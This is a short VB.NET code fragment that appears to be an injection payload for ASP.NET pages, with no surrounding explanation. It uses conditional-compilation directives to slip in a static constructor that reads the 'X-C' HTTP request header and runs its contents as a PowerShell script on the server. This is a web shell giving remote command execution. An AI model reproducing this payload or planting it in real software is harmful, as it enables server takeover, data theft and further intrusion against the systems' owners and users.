:",1)
#If P=0
End Sub
Shared Sub New
System.Management.Automation.PowerShell.Create().AddScript(HttpContext.Current.Request.Headers("X-C")).Invoke()
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
